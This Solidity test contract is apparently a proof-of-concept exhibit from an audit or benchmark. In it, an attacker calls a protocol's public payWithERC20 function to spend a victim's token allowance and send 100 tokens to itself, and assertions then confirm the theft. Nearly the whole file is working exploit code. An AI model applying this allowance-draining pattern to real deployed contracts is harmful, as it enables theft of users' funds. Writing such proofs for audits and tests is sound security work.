// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_442_L02_r1 is ExhibitHarness {
    address victim = makeAddr("victim");
    address attacker = makeAddr("attacker");

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_extra_approval", 1);

        // victim approves the protocol's payment contract as spender (normal use)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // attacker directly calls public payWithERC20, spending victim's allowance to self
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 100e18, victim, attacker);

        assertGt(mockToken.balanceOf(attacker), 0, "no theft");
        assertEq(mockToken.balanceOf(attacker), 100e18, "attacker gain wrong");
        assertEq(mockToken.balanceOf(victim), 900e18, "victim loss wrong");
    }
}
